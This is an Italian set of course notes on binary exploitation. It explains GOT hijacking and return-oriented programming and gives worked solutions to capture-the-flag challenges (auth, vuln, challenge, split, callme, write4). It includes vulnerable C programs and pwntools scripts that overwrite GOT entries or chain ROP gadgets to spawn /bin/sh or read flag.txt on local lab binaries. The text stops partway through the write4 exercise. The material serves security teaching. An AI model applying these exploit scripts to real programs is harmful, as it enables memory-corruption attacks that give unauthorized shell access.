- Partial RELRO: parte del GOT è di sola lettura (parte che gestisce le variabili globali che non ci riguarda), ma le funzioni hanno comunque dei problemi. Di fatto, possiamo fare il GOT
- compatibile con il lazy linking
- è ancora possibile l’hijacking

Un esempio in gdb-peda:

![Image on page 207, not described yet](images/ab2a2f167f26.webp)

In *pwntools*, convertire sempre gli indirizzi in little endian, altrimenti i programmi potrebbero crashare. Per quanto riguarda gli esercizi:

1) Can you spawn a shell and get the flag?

2) If you mess some bytes around, you might print the flag :)

3) This is a position-independent binary which gives you a module address, and a trivial write-what-where. Can you spawn a shell?

## Esercizi Lezione 16

(ricordarsi sempre di fare tasto dx sui file binari ELF e renderli “Eseguibile” oppure eseguire *chmod +x* *nomefile*)

1) GOT: Testo e Soluzione (Soluzione loro https://tcode2k16.github.io/blog/posts/picoctf-2018-writeup/binary-exploitation/ Testo *can you spawn a shell and get the flag?*

Sono presenti vari file, un file *auth* binario senza estensione, un file C omonimo, un Makefile e un “flag.txt”. Il testo del file C è quello che segue:

```
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <sys/types.h>
void win() {
  system("/bin/sh");
}
int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  char buf[256];
  unsigned int address;
  unsigned int value;
  puts("I'll let you write one 4-byte value to memory. Where would you like to write this 4-byte value?");
  scanf("%x", &address);
  sprintf(buf, "Okay, now what value would you like to write to 0x%x", address);
  puts(buf);
  scanf("%x", &value);
  sprintf(buf, "Okay, writing 0x%x to 0x%x", value, address);
  puts(buf);
  *(unsigned int *)address = value;
  puts("Okay, exiting now...\n");
  exit(1);
}
```

Soluzione

Dando un occhio al programma, abbiamo che la funzione da chiamare è proprio *win*. Eseguendo il programma, eseguiamo una scrittura di un valore in un indirizzo, dopodiché si esce dalla funzione. Esaminando la sicurezza con gdb-peda, vediamo che siamo in Partial RELRO, quindi possiamo cercare di scrivere nella GOT.

Il nostro primo passo è estrarre l'indirizzo GOT della funzione *puts* e l'indirizzo della funzione *win*. Questo potrebbe essere fatto facilmente con *radare2*.

I comandi che immettiamo sono:

- *r2 ./auth*
- *aaaa* (vedo i blocchi, dimensione e nome di ogni funzione)

![Image on page 208, not described yet](images/e406640543bf.webp)

Da qui, usiamo il comando *pd* per stampare il disassembler di una funzione, usando il numero di inizio e una handle con la @. Per esempio, per vedere le chiamate della funzione *puts*, usiamo *pd 1 @sym.imp.puts*:

![Image on page 208, not described yet](images/065d1c94d6c9.webp)

Come si vede, in questo caso abbiamo dei riferimenti esterni alla funzione *main*, nello specifico 4 indirizzi esterni. Noi possiamo provare a sfruttare la vulnerabilità della funzione saltando direttamente all’indirizzo della funzione *win* con il nostro *pwntools*.

In particolare, consideriamo l’indirizzo della *puts* (che può variare, nel caso mio è, togliendo *0x* sempre) 080483d0, mentre l’indirizzo della funzione *win* è 0804854b, e tutto quello che c’è da fare è sostituirlo.

Similmente, si può farlo sulla funzione *exit*, che viene sempre chiamata. Quest’ultima è la soluzione che adotto, in quanto quella ufficiale non funzionante. *from pwn import \** *p = process("./auth")* *e = ELF("./auth")* \#the program requires to send an address and we're gonna send the "exit" function, exchanging it with "win" one *p.sendline(hex(e.got\['exit'\]))* *p.sendline(hex(e.symbols\['win'\]))* *p.interactive()*

L’esecuzione chiamerà correttamente *bin/sh*, permettendoci di ottenere la flag:

![Image on page 209, not described yet](images/0875af8332a4.webp)

2) No Pie GOT: Testo e Soluzione

Per una soluzione un po’ alternativa e altre piccole challenge simili: https://tcode2k16.github.io/blog/posts/picoctf-2019-writeup/binary-exploitation/

Testo

```
if you mess some bytes around, you might print the flag :)
```

Sono presenti vari file, un file *vuln* binario senza estensione, un file C omonimo, un Makefile e un “flag.txt”. Il testo del file C è quello che segue:

```
#include <stdlib.h>
#include <stdio.h>
#include <string.h>
```

*\#define FLAG\_BUFFER 128*

```
void win() {
  char buf[FLAG_BUFFER];
  FILE *f = fopen("flag.txt","r");
  fgets(buf,FLAG_BUFFER,f);
  puts(buf);
  fflush(stdout);
}cat
```

*int \*pointer;*

```
int main(int argc, char *argv[])
{
   puts("You can just overwrite an address, what can you do?\n");
   puts("Input address\n");
   scanf("%d",&pointer);
   puts("Input value?\n");
   scanf("%d",pointer);
   puts("The following line should print the flag\n");
   exit(0);
}
```

Soluzione

Si nota che questa challenge è uguale a prima, una funzione *win*() e una funzione *puts* da sovrascrivere all’interno del main. Controllando con *checksec*, notiamo che anche qui le protezioni sono disabilitate e possiamo letteralmente scrivere il codice come vogliamo. In questo caso, sfruttiamo la funzione *exit* rispetto a quella *win*.

Eseguendo con GDB, si nota che l’indirizzo della chiamata ad una shell viene mandato all’indirizzo 0xffffd2e9, contenuto nello SP, contenuto in ESI.

![Image on page 211, not described yet](images/ba6a455e478f.webp)

Non avendo rilocazioni dinamiche dello stack, possiamo scrivere uno script che sfrutta gli indirizzi all’interno della GOT; infatti, gli indirizzi potrebbero cambiare ricompilando, quindi non possiamo fare esattamente come prima in cui erano inseriti staticamente (attenzione al nome della challenge: siccome non c’è PIE e quindi sovrascriviamo la entry *.got.plt* per l’indirizzo di *exit* e viene chiamata *win* al posto di quest’ultima). *from pwn import \** \# Set up pwntools for the correct architecture *context.binary = './vuln'* *import os* *io = process (context.binary.path)* \# Load up a copy of the ELF so we can look up its GOT and symbol table *elf = context.binary* \#access got and symbols to take addresses *exit\_got=elf.got\['exit'\]* *win\_addr=elf.symbols\['win'\]* \#we see where the addresses are actually located *log.info("Address of 'exit' .got.plt entry: {}".format(hex(exit\_got)))* *log.info("Address of 'win': {}".format(hex(win\_addr)))* \#in Radare2 we see this \#\[0x080484b0\]\> afl \#0x080485c6 3 153 sym.win \#0x08048460 1 6 sym.imp.exit \#then, we override the addresses the same way as the exercise prior to this one *io.sendlineafter('address\\n', str(exit\_got))* *io.sendlineafter('value?\\n', str(win\_addr))* \#Alternatively with: io.sendline(str(exit)) io.sendline(str(win)) \#print result in the end *print(io.recvall())*

Questo funziona correttamente:

![Image on page 212, not described yet](images/1481d295e7ca.webp)

3) Pie GOT: Testo e Soluzione

Testo

*This is a position-independent binary which gives you a module address, and a trivial write-what-where.* *Can you spawn a shell?*

Sono presenti un file binario *challenge* senza estensione, un file C omonimo e un Makefile.

Il contenuto del file *challenge.c* sarebbe il seguente:

```
#include <stdio.h>
#include <stdlib.h>
int oh_look_useful() {
    system("/bin/sh");
}
int main() {
    void *infoleak = &main;
    write(1, &infoleak, sizeof(infoleak));
    while(1) {
        void **where;
        void *what;
        read(0, &where, sizeof(where));
        read(0, &what, sizeof(what));
        printf("*%p == %p\n", where, what);
        *where = what;
```

Questo codice sembra essere una semplice implementazione di un tipo di vulnerabilità nota come vulnerabilità "write-what-where".

La vulnerabilità consente a un utente malintenzionato di scrivere un valore a un indirizzo di memoria specificato, permettendo potenzialmente di modificare il comportamento del programma in modi non previsti. Questo può essere sfruttato da un aggressore per ottenere accesso non autorizzato a informazioni sensibili o per eseguire codice arbitrario con i privilegi del programma vulnerabile.

La funzione *oh\_look\_useful* non è utilizzata nel codice e sembra essere inclusa come segnaposto che un utente malintenzionato potrebbe riempire con il proprio codice dannoso. La funzione di sistema viene chiamata con l'argomento "/bin/sh", che potrebbe essere utilizzato per eseguire comandi shell arbitrari con i privilegi del programma vulnerabile.

In genere si ritiene che le migliori pratiche per evitare vulnerabilità come questa nel software siano l'esecuzione di un'adeguata convalida dell'input e la garanzia che l'accesso alla memoria avvenga in modo sicuro.

Questa sfida è molto simile alla precedente, ma come suggerisce il nome, questa volta abbiamo un eseguibile PIE (come dice il nome, ma visibile con *checksec*) e quindi non sappiamo dove si troverà il GOT quando il programma viene caricato in memoria (non possiamo usare il GOT Hijacking).

Possiamo inoltre notare dal main che viene letteralmente mandato in scrittura in leak l’indirizzo del *main*; in questo modo, pur non avendo la GOT, abbiamo che useremo esattamente quell’indirizzo per eseguire correttamente il pwning.

Letteralmente, faremo quello che abbiamo fatto prima, aprendo il file, ricevendo l’indirizzo del main e scambiandolo con la funzione *oh\_look\_useful*(*)*. Come al solito, useremo *pwntools*.

Per fare tutto questo possiamo notare disassemblando il codice che è presente una funzione *read* che rialloca dinamicamente l’indirizzo della funzione letta; in questo caso, vogliamo evidentemente che sia proprio *oh\_look\_useful*:

![Image on page 213, not described yet](images/f3233a46e4c5.webp)

In questo modo, a quella locazione possiamo scrivere staticamente una funzione e assicurarci che sia chiamata correttamente con un *write-what-where*. *from pwn import \** \# The target binary is 64-bit. \# While we can explicitly specify the architecture and other things \# in the context settings, we can also absorb them from the file. *context.binary = './challenge'* \# Create an instance of the process to talk to *io = process(context.binary.path)* \# Receive the address of main function *main = io.unpack()* \# Load up a copy of the ELF so we can look up its GOT and symbol table *elf = context.binary* \# Fix up its base address. This automatically updates all the symbols. *elf.address = main - elf.symbols\['main'\]* \# We want to overwrite the pointer for "read" *where = elf.got\['read'\]* \# We want to overwrite it with the address of the function that gives us a shell *what = elf.symbols\['oh\_look\_useful'\]* *log.info("Main: %x" % main)* *log.info("Address: %x" % elf.address)* *log.info("Where: %x" % where)* *log.info("What: %x" % what)* \# Send the payload *io.pack(where)* *io.pack(what)* \# Enjoy the shell *io.interactive()*

La soluzione funziona correttamente; per quanto non sia chiaro, non ci viene richiesta una flag, ma semplicemente sfruttare una vulnerabilità in modo analogo alla challenge precedente e quindi spawnare una shell.

Alternativamente *from pwn import \** *context.binary = "./challenge"* *io = process("./challenge")* *main = io.unpack()* *elf = ELF("./challenge")* *elf.address = main - elf.symbols\["main"\]* *where = elf.symbols\["read"\]* *what = elf.symbols\["oh\_look\_useful"\]* *io.pack(where)* *io.pack(what)* *io.interactive()*

## Lezione 17: Return Oriented Programming (ROP) – Pier Paolo Tricomi  214

W⊕X indicato anche come

- No-Execute (NX, nome originale di Linux)
- Data Execution Prevention (DEP, successivamente in Windows) è una mitigazione (mitigation/contromisura) per prevenire l'iniezione di codice (code injection).

Nessuna mappatura di memoria è scrivibile ed eseguibile contemporaneamente.

La CPU va in errore quando si tenta di eseguire dalla memoria NX (in particolare si ha un NX bit, che è una tecnologia utilizzata nelle CPU per segregare aree di memoria da utilizzare per la memorizzazione delle istruzioni del processore o per la memorizzazione dei dati, una caratteristica normalmente presente solo nei processori con architettura Harvard. Tuttavia, il bit NX è sempre più utilizzato nei processori convenzionali con architettura von Neumann per motivi di sicurezza).

Non possiamo iniettare il nostro codice; usiamo quello che c'è già. Questo si chiama *code reuse attack*. Idea: isolare *piccoli pezzi di codice/sequenze di istruzioni* (chiamate *gadget*) che fanno cose semplici e usarli come *blocchi di costruzione*. I gadget eseguono tipicamente piccole operazioni (es., impostare un registro, scrivere in memoria ..) Concatenandoli, si possono costruire payload (carichi di dati= complessi che fanno qualsiasi cosa si voglia. Ma come concatenarli?

Tecnica di riutilizzo del codice più comune, basata su:

- Identificare i gadget ROP che terminano con un'istruzione *ret*
- Controllare lo stack, concatenando i gadget uno dopo l'altro

Partendo dallo stack del chiamante (caller) e del chiamato (callee), sovrascriviamo l’indirizzo di ritorno per ospitare i gadget, in maniera tale da avere uno spazio più grande rispetto a quello di “Return Address”, sovrascrivendo anche il frame del chiamante:

![Image on page 215, not described yet](images/2f7d69a91c02.webp)

Quello che viene fatto in una successiva sequenza di immagini è sovrascrivere tutti gli indirizzi di ritorno, inserendo correttamente anche un padding per poter permettere questa azione regolarmente:

![Image on page 215, not described yet](images/05ae01732cdb.webp)

![Image on page 216, not described yet](images/6133ca6996cf.webp)

![Image on page 216, not described yet](images/517a4a33d3ea.webp)

Il gadget deve terminare con un istruzione di *return* (ret).

Vediamo l’esempio di un attacco *ROP Chain*, tale da riuscire a chiamare *system(“/bin/sh”)* (quindi una shell). Questo tipo di attacchi cercano di sfruttare funzioni già presenti normalmente non eseguite a runtime; in questo modo, il programma esce tranquillamente e non crasha.

Lo stack pointer considera il primo gadget e parte dovendo eseguire due istruzioni *pop* su due registri, poi ritornando:

![Image on page 216, not described yet](images/97c0308385c0.webp)

Lo stack pointer si muove verso il successivo indirizzo scrivibile, andando ad inserire in *rax* l’indirizzo scrivibile come *rax = WADDR.* Successivamente, lo stack pointer si sposta e viene scritto */bin/sh\\x00* su *rbx*, come segue:

![Image on page 216, not described yet](images/3ceb9bc38155.webp)

Spostandoci verso il gadget successivo, ecco che lo stack pointer avanza verso il gadget successivo e considera un nuovo indirizzo scrivibile, nuovamente */bin/sh\\x00*:

![Image on page 217, not described yet](images/41526e6c7dd5.webp)

Eseguiamo una *pop*, poi ritornando l’indirizzo di scrittura *waddr*; questo permette di riscrivere l’indirizzo di ritorno, arrivando dove vogliamo noi, quindi verso l’istruzione *system(“/bin/sh”)*

![Image on page 217, not described yet](images/da5d8089484c.webp)

![Image on page 217, not described yet](images/667fbe3991a3.webp)

Nel creare catene di ROP, si gioca con lo Stack Pointer.

Alcune istruzioni macchina (ad esempio, MOVAPS, che sposta numeri decimali packed FP) richiedono che il puntatore allo stack sia allineato a 16 byte per funzionare.

Ad esempio, MOVAPS è utilizzata dalla funzione *system*

- Prima di chiamare *system*, dobbiamo assicurarci che il puntatore allo stack (valore di RSP) sia allineato a 16 byte (l'ultima cifra deve essere 0, in esadecimale).

Se il puntatore allo stack non è allineato (l'ultima cifra è 8), dobbiamo allinearlo.

Abbiamo bisogno di qualcosa che agisca come una NOP al contrario.

In PWN, una NOP potrebbe essere un gadget contenente solo un'istruzione RET. (dato che un indirizzo in x64 è lungo 8 byte e un RET aumenterà il puntatore dello stack di 8 byte, possiamo allineare nuovamente RSP).

*Come trovare dei gadget*?

Si usa *ROPgadget*, strumento solitamente fornito con *radare2*. https://github.com/JonathanSalwan/ROPgadget

*ROPgadget -- binary \[binary\] \| grep “what you need”*

Ad esempio, per trovare i gadget usando *rax*, si può fare:

*ROPgadget --binary ./a.out \| grep “rax”*

Altri strumenti:

- ropper (https://scoding.de/ropper/)
- Lo strumento *rop* nella libreria *pwntools* (https://docs.pwntools.com/en/stable/rop/rop.html)

Per gli esercizi:

1) I'll let you in on a secret; a useful string "/bin/cat flag.txt" is present in this binary, as is a call to system(). It's just a case of finding them and chaining them together to make the magic happen.

2) How do you make consecutive calls to a function from your ROP chain that won't crash afterwards?

3) Our favourite string "/bin/cat flag.txt" is not present this time. Can you write it in the binary?

Riferimento ottimo: https://ctf101.org/binary-exploitation/return-oriented-programming/

## Esercizi Lezione 17

(ricordarsi sempre di fare tasto dx sui file binari ELF e renderli “Eseguibile” oppure eseguire *chmod +x* *nomefile*)

1) Split: Testo e Soluzione

Testo

*I'll let you in on a secret; a useful string "/bin/cat flag.txt" is present in this binary, as is a call to system(). It's* *just a case of finding them and chaining them together to make the magic happen.*

Nella stessa cartella ci sono un file binario senza estensione *split* e un file “flag.txt”.

Soluzione

In questa challenge, ispezioniamo il file binario con uno strumento qualsiasi, ad esempio radare2. Notiamo, tra la lista delle funzioni presenti, due funzioni interessanti:

- *usefulFunction*, che contiene una chiamata a *system(“bin/ls”)* memorizzata in *edi*. Questo significa che eseguendo questa funzione, listeremmo tutti i file nella cartella del file binario.

![Image on page 218, not described yet](images/e0bb1c653065.webp)

- *pwnme*, che legge il dato, stampa quanto letto e dice “Thank you”!

![Image on page 218, not described yet](images/b511526b66ad.webp)

Piazzando un break sul main, possiamo notare che la chiamata alla shell viene passata tramite RDX:

![Image on page 220, not described yet](images/ac4618471d9c.webp)

L’idea potrebbe essere quella di sfruttare il codice che è già presente e spostare in cima ai registri chiamati (secondo le convenzioni x64) a RDI. Possiamo effettuare una chiamata in base all’offset di quel registro, per poi chiamare correttamente la shell; in altri termini, un ROP gadget.

Ci sono vari modi con cui questo è fattibile, per esempio usiamo *ROPgadget* (con comando seguente): *ROPgadget --binary split \| grep "rdi"*

![Image on page 220, not described yet](images/eef528f5c968.webp)

Un gadget è letteralmente un pezzo di codice assembly che si usa per costruire uno stack su cui chiamare istruzioni ed eseguire modifiche; normalmente, consideriamo istruzioni del tipo *pop* e terminanti con *ret*. Troviamo esattamente ciò di cui abbiamo bisogno all’indirizzo *0x4007c3: pop rdi; ret.*

Ora abbiamo bisogno del comando */bin/cat flag.txt* (una stringa in questo caso), che sappiamo già esiste da qualche parte nel binario. Questa ci permette di mettere la chiamata in *rdi* e poi chiamare *system()*. Possiamo notare che con il comando *f~useful* in Radare2 è presente dentro *usefulString*, la quale disassemblata mostra esattamente quello che ci serve:

![Image on page 220, not described yet](images/a2baeac9eeca.webp)

Similmente, per trovarlo tra i simboli della sezione .data, possiamo usare il comando *iz*:

![Image on page 220, not described yet](images/9fa3ed8e68bb.webp)

Notiamo che la stringa a cui vogliamo saltare è *0x00601060*

Ora abbiamo bisogno dell'indirizzo di system(). Possiamo trovarlo usando il comando di sistema *p (print)* in gdb. Si può notare che sta all’indirizzo *0x400560* dalla lista delle funzioni.

![Image on page 220, not described yet](images/e1ce1dcf67b4.webp)

Abbiamo l'indirizzo di system, quindi ora possiamo costruire il nostro script pwntools. Consideriamo che tutti gli indirizzi sono a 32 byte; per garantire l’indirezione correttamente, occorre usarne 40, in quanto sarebbero 32+8. Costruiamo la nostra ROP chain sotto con *pwntools*.

La struttura della rop chain è:

```
offset_padding + pop_rdi_gadget + print_flag_cmd + system_addr
```

*io = process('./split')* *gadget = p64(0x4007c3)* *print\_flag = p64(0x601060)* *system = p64(0x400560)* *payload = b"A"\*40* *payload += gadget* *payload += print\_flag* *payload += system* *io.sendline(payload)* *io.recvall()*

A volte potrebbe accadere, nella costruzione di catene ROP, che lo stack non sia più allineato a 16 byte. Come nelle reverse challenges, inseriamo i NOP per allinearci con lo stack; in questo contesto, è come avere un gadget che contiene ret.

Ciò può causare problemi per istruzioni come i *movaps*, che richiedono questo allineamento. L'istruzione *movaps* viene utilizzata da *system()*, il che significa che, prima di chiamare *system()*, il nostro stack deve essere allineato a 16 byte (l'indirizzo *RSP* deve terminare con 0). Nelle immagini seguenti possiamo vedere che *RSP* termina con 8 (db18), il che significa che non è allineato, e riceviamo un *SIGSEGV* prima della stampa della bandiera.

![Image on page 221, not described yet](images/ec6008b10d15.webp)

Per risolvere questo problema, è necessario allineare il puntatore dello stack prima della chiamata a system(), spostandolo di 8 byte. Lo stack pointer (*RSP*) leggerà quell'indirizzo (che è esattamente 8 byte nell'architettura a 64 bit) e quindi verrà nuovamente allineato correttamente. Creiamo quindi un ROP gadget contenente solo un'istruzione *ret*. Ad esempio, ne troviamo uno in *0x40053e.*

![Image on page 221, not described yet](images/6046f07753bb.webp)

*ROPgadget --binary split \| grep "ret"*

Possiamo inserire questo gadget prima della chiamata *system()* e tutto dovrebbe funzionare bene ora. Attenzione; l’ordine di costruzione del payload è fondamentale. Se non si segue questo sotto (gadget – flag – allineamento a prima di “system” – system) non funzionerà!

```
offset_padding + pop_rdi_gadget + print_flag_cmd + gadget2 +
system_addr
```

*from pwn import \** *io = process('./split')* *\# Gadget per pop rdi* *gadget = p64(0x4007c3)* *\# Stampa bandiera (cat flag.txt)* *print\_flag = p64(0x601060)* *\#indirizzo* *di sistema* *system = p64(0x400560)* *\# Invia il payload* *payload = b"A"\*40 \#riempire il buffer fino all'indirizzo ret (buffer overflow)* *payload += gadget* *payload += print\_flag* *payload += p64(0x40053e)* *payload += system* *io.sendline(payload)* *io.interactive()*

![Image on page 222, not described yet](images/bb0392f79c02.webp)

2) Callme: Testo e Soluzione

Testo

*Failure is not an option*

*How do you make consecutive calls to a function from your ROP chain that won't crash afterwards? If you* *keep using the call instructions already present in the binary your chains will eventually fail. Consider why* *this might be the case.*

*Procedure Linkage*

*The Procedure Linkage Table (PLT) is used to resolve function addresses in imported libraries at runtime, it's* *worth reading up about it and how lazy binding works. Even better, go ahead and step through the lazy* *linking process in a debugger, it's important you understand what resides at the addresses reported to you* *by commands like rabin2 -i \<binary\> and rabin2 -R \<binary\> \[remember: this command comes from radare2,* *it doesn’t fall from the sky, but imagine if they tell you useful things, nvm me\].*

*Correct order*

*I'll tell you the following:*

*You must call the callme\_one(), callme\_two() and callme\_three() functions in that order, each with the* *arguments 0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d e.g.* *callme\_one(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d) to print the flag.*

*The solution here is simple enough, use your knowledge about what resides in the PLT to call the callme\_* *functions in the above order and with the correct arguments.*

*Don't get distracted by the incorrect calls to these functions made in the binary, they're there to ensure* *these functions get linked. You can also ignore the .dat files and encrypted flag in this challenge, they're* *there to ensure the functions must be called in the correct order.*

Sono presenti nella cartella vari file *.dat* (cioè, formato dati che varia in base allo specifico programma usato per crearlo), nello specifico, due file *key1* e *key2*, un file dat *encrypted\_flag*, un file binario senza estensione *callme* e una libreria condivisa dinamicamente linkata (*.so*, *dynamically linked shared object* *library)* chiamata *libcallme*.

Eseguendo il file notiamo che il bit NX è attivo e non possiamo eseguire sullo stack; possiamo invece usare le tecniche ROP.

Dalla descrizione, sappiamo che dobbiamo chiamare *callme\_one()*, *callme\_two()* e *callme\_three()* funzioni in questo ordine, ciascuna con gli argomenti *0xdeadbeefdeadbeef*, *0xcafebabecafebabe*, *0xd00df00dd00df00d* ad esempio callme\_one(*0xdeadbeefdeadbeef*, *0xcafebabecafebabe*, *0xd00df00dd00df00d*) per stampare la bandiera.

Innanzitutto, usiamo radare2 per trovare gli indirizzi delle tre funzioni (*r2 callme – aaaa - afl*)

![Image on page 223, not described yet](images/10d6fdb2e72c.webp)

Ecco gli indirizzi, prendiamone nota: *callme\_one = 0x00400720* *callme\_two = 0x00400740* *callme\_three = 0x004006f0*

Ora abbiamo bisogno di un gadget per popolare i registri per la chiamata. In x64, i registri sono in ordine *rdi*, *rsi* e rdx (riferimento, perché fanno fatica a scriverlo: *x64 calling conventions*).

Usiamo un ROP gadget, in quanto, eseguendo l’esercizio, vi è un chiaro riferimento a ROP e si intuisce dalla natura del programma che si tratta di una cosa simile a prima.

Inoltre, ancora tra le funzioni abbiamo *pwnme* e *usefulFunction*.

La funzione *pwnme* è uguale a prima (si vede il chiaro buffer overflow eseguibile su 32+8 come prima):

![Image on page 223, not described yet](images/ba625b23491a.webp)

Invece, *usefulFunction* serve a effettuare le chiamate come ci interessa (notando che gli argomenti sono 4,5,6, almeno in teoria. Disassemblando una delle funzioni in Ghidra si vede in realtà che si chiama (1,2,3)):

![Image on page 223, not described yet](images/763b7f32b88f.webp)

![Image on page 223, not described yet](images/78f211c54adb.webp)

Come nell'esercizio precedente, il modo migliore per popolare un registro è usare una pop, con il valore messo nella parte superiore dello stack (RSP). Usiamo un gadget per farlo sul registro che in x64 viene chiamato per primo, dunque “rdi”. Usiamo un’istruzione *pop*, per piazzare il valore in cima allo stack. Quindi vediamo se ci sono gadget che possono aiutarci, usando *ROPgadget --binary callme \| grep "rdi"*:

![Image on page 224, not described yet](images/e2bb65c61136.webp)

Il gadget ottimo a cui siamo interessati è a *0x000000000040093c*, in quanto notiamo che considera esattamente i primi 3 indirizzi in x64. Prendiamo nota anche di questo indirizzo.

Si noti che nella cartella è presente *libcallme.so*; loro non lo considerano neppure (sia mai fare cose utili, per carità), ma diamogli un’occhiata con radare2.

![Image on page 224, not described yet](images/95b4cbdd91d3.webp)

Notiamo l’ordine vero di chiamata attuale delle funzioni.

Andando a disassemblare ad esempio *callme\_one*:

![Image on page 224, not described yet](images/6b12314f8242.webp)

Si può notare che i valori di EDI, ESI e EDX vengono salvati nei posti dello stack riservati alle variabili locali. Possiamo vedere che EDI viene confrontato con 1, ESI con 2 e EDX con 3. Pertanto, la nostra catena di ROP dovrà includere un modo per salvare i valori in questi registri prima di chiamare le funzioni callme. Usando il comando rabin2 -s callme \| grep useful notiamo cose interessanti:

![Image on page 224, not described yet](images/fd16898102ca.webp)

*usefulGadgets* non è una funzione, ma una serie di gadget utili; notiamo che il gadget di prima è esattamente quello presente qui.

![Image on page 225, not described yet](images/1bf9c6e074e5.webp)

Usando quindi il gadget che esegue 3 volte la pop sulla base di 3 valori precedenti e, come si vede, inclusi nelle chiamate di sistema della funzione, si riesce correttamente ad eseguire l’exploit.

La struttura sarebbe come segue (con il caricamento di 1,2,3 nei registri):

![Image on page 225, not described yet](images/8efd5e0b7a76.webp)

![Image on page 225, not described yet](images/8fd2b6fbb892.webp)

Su tutte e tre le funzioni, c’è un controllo comune:

![Image on page 225, not described yet](images/5a3786b07c31.webp)

Comodamente, gli indirizzi delle tre funzioni *callme* si trovano anche con

```
rabin2 -s callme | grep callme_
```

![Image on page 225, not described yet](images/1bd01ed9f766.webp)

La challenge dice che dobbiamo chiamare le funzioni usando come argomenti *0xdeadbeefdeadbeef*, *0xcafebabecafebabe*, *0xd00df00dd00df00d*. Possiamo inserire questi valori nel nostro buffer subito dopo la chiamata al gadget. In questo modo,

- quando viene chiamato il gadget, l'RSP punterà a *0xdeadbeefdeadbeef* e *pop rdi* inserirà quel valore in *rdi*.
- RSP ora punterà a *0xcafebabecafebabe*, e con *pop rsi* abbiamo messo quel valore in *rsi*.
- Lo stesso vale per il terzo parametro.

Per raggiungere l’Instruction Pointer, dobbiamo passare (32+8) byte di dati spazzatura.

![Image on page 226, not described yet](images/f5e281671416.webp)

In questo modo, effettuiamo l’indirezione correttamente.

La nostra ROP chain si compone come a lato.

Attenzione: anche qui lo stack è disallineato (almeno per me). Occorre quindi prendersi un gadget contenente solo “ret” prima di tutte le altre chiamate e dopo l’offset. Quindi come codice: *from pwn import \** *only\_ret\_gadget = p64(0x00000000004006be)* \#define addresses of functions *callme\_one = p64(0x00400720)* *callme\_two = p64(0x00400740)* *callme\_three = p64(0x004006f0)* \#gadget to populate registers *pop\_three\_reg = p64(0x000000000040093c)* \# pop rdi ; pop rsi ; pop rdx ; ret \#create the payload, starting with 40 bytes to make buffer overflow happening and putting the first gadget as the return address, to start our chain *payload = b"A"\*40* *payload += only\_ret\_gadget* *payload += pop\_three\_reg* *payload += p64(0xdeadbeefdeadbeef)* \#load into rdi *payload += p64(0xcafebabecafebabe)* \#load into rsi *payload += p64(0xd00df00dd00df00d)* \#load into rdx *payload += callme\_one* \# call1 *payload += pop\_three\_reg* *payload += p64(0xdeadbeefdeadbeef)* \#load into rdi *payload += p64(0xcafebabecafebabe)* \#load into rsi *payload += p64(0xd00df00dd00df00d)* \#load into rdx *payload += callme\_two* \# call2 *payload += pop\_three\_reg* *payload += p64(0xdeadbeefdeadbeef)* \#load into rdi *payload += p64(0xcafebabecafebabe)* \#load into rsi *payload += p64(0xd00df00dd00df00d)* \#load into rdx *payload += callme\_three* \# call3

![Image on page 226, not described yet](images/0b7b262f4caf.webp)

*io = process("./callme")* *io.recvuntil("\> ")* *io.sendline(payload)* *print(io.recvall())*

3) Write4: Testo e Soluzione

Testo

*Cord cut*

*Our favourite string "/bin/cat flag.txt" is not present this time. Although you'll see later that there are other* *ways around this problem, such as resolving dynamically loaded libraries and using the strings present in* *those, we'll stick to the challenge goal which is learning how to get data into the target process's virtual* *address space via the magic of ROP.*

*Differences*

*Things have been rearranged a little for this challenge; the printing logic has been moved into a separate* *library. The stack smash also takes place in a function within that library, but don't worry, this will have no* *effect on your ROP chain. A PLT entry for a function named print\_file() exists within the challenge binary,* *simply call it with the name of a file you wish to read (like "flag.txt") as the 1st argument.*

*Read/Write*

*The important thing to realise is that ROP is just a form of arbitrary code execution and if we're creative we* *can leverage it to do things like write to or read from memory. The question is what mechanism are we* *going to use to solve this problem, is there any built-in functionality to do the writing or do we need to use* *gadgets? In this challenge we won't be using built-in functionality since that's too similar to the previous* *challenges, instead we'll be looking for gadgets that let us write a value to memory such as mov \[reg\], reg.* *What/Where*

*The most important thing to consider in this challenge is where we're going to write our "flag.txt" string.* *Use rabin2 or readelf to check out the different sections of this binary and their permissions. Learn a little* *about ELF sections and their purpose. Consider how much space each section might give you to work with* *and whether corrupting the information stored at these locations will cause you problems later if you need* *stability from this binary.*

*Decisions, decisions*

*Once you've figured out how to write your string into memory and where to write it, go ahead and call* *print\_file() with its location as your only argument.*

Anche qui abbiamo un file binario senza estensione *write4*, un file “flag.txt”, un file .so “libwrite4” e il testo. Soluzione

In questa sfida, dobbiamo stampare la flag usando la funzione *print\_file*.

Sfortunatamente, non abbiamo la bandiera della stringa “flag.txt” nella bandiera, quindi l'obiettivo è scriverla in memoria. Come suggerito, dobbiamo trovare un gadget simile a *mov \[rax\], rbx* per scrivere un valore in memoria (in questo caso, il valore di *rbx* va all'indirizzo puntato da *rax*).

Quindi, l'obiettivo è scrivere "*flag.txt*" da qualche parte nella memoria, quindi chiamare *print\_flag* per stampare quel file. Ispezioniamo il binario come sempre. Troviamo la stessa funzione pwn con vulnerabilità di overflow del buffer (quindi 40 byte di garbage saranno utilizzati per iniziare la ropchain).

Ispezioniamo il file *libwrite4.so* e troviamo tutte le funzioni presenti. Notiamo ancora una volta *pwnme* che esegue spostamenti di registri con *puts*; probabile che si debba sfruttarla per la ROP chain con un buffer overflow di 40 byte.

Disassembliamo ora il file *write4* e ancora una volta troviamo la funzione *usefulFunction* che ci mostra come viene stampato un file:

![Image on page 228, not described yet](images/1d74c2c75591.webp)

![Image on page 228, not described yet](images/9c186bf618b0.webp)

Presumiamo che il file da stampare sia proprio la flag. Vediamo già l'indirizzo di *sys.imp.print\_file*, prendiamo nota di questo, poiché lo useremo presto:

*Print\_file = 0x00400510*

![Image on page 228, not described yet](images/892f20bcf8f0.webp)

Ora, come possiamo scrivere qualcosa nella memoria?

Innanzitutto, dobbiamo trovare una sezione del programma che sia scrivibile.

Possiamo ispezionare le sezioni usando *readelf* (mostra l’offset di ciascun simbolo della base della sezione rispetto a cui si trova) o il comando iS (che mostra le sezioni) in *radare2*:

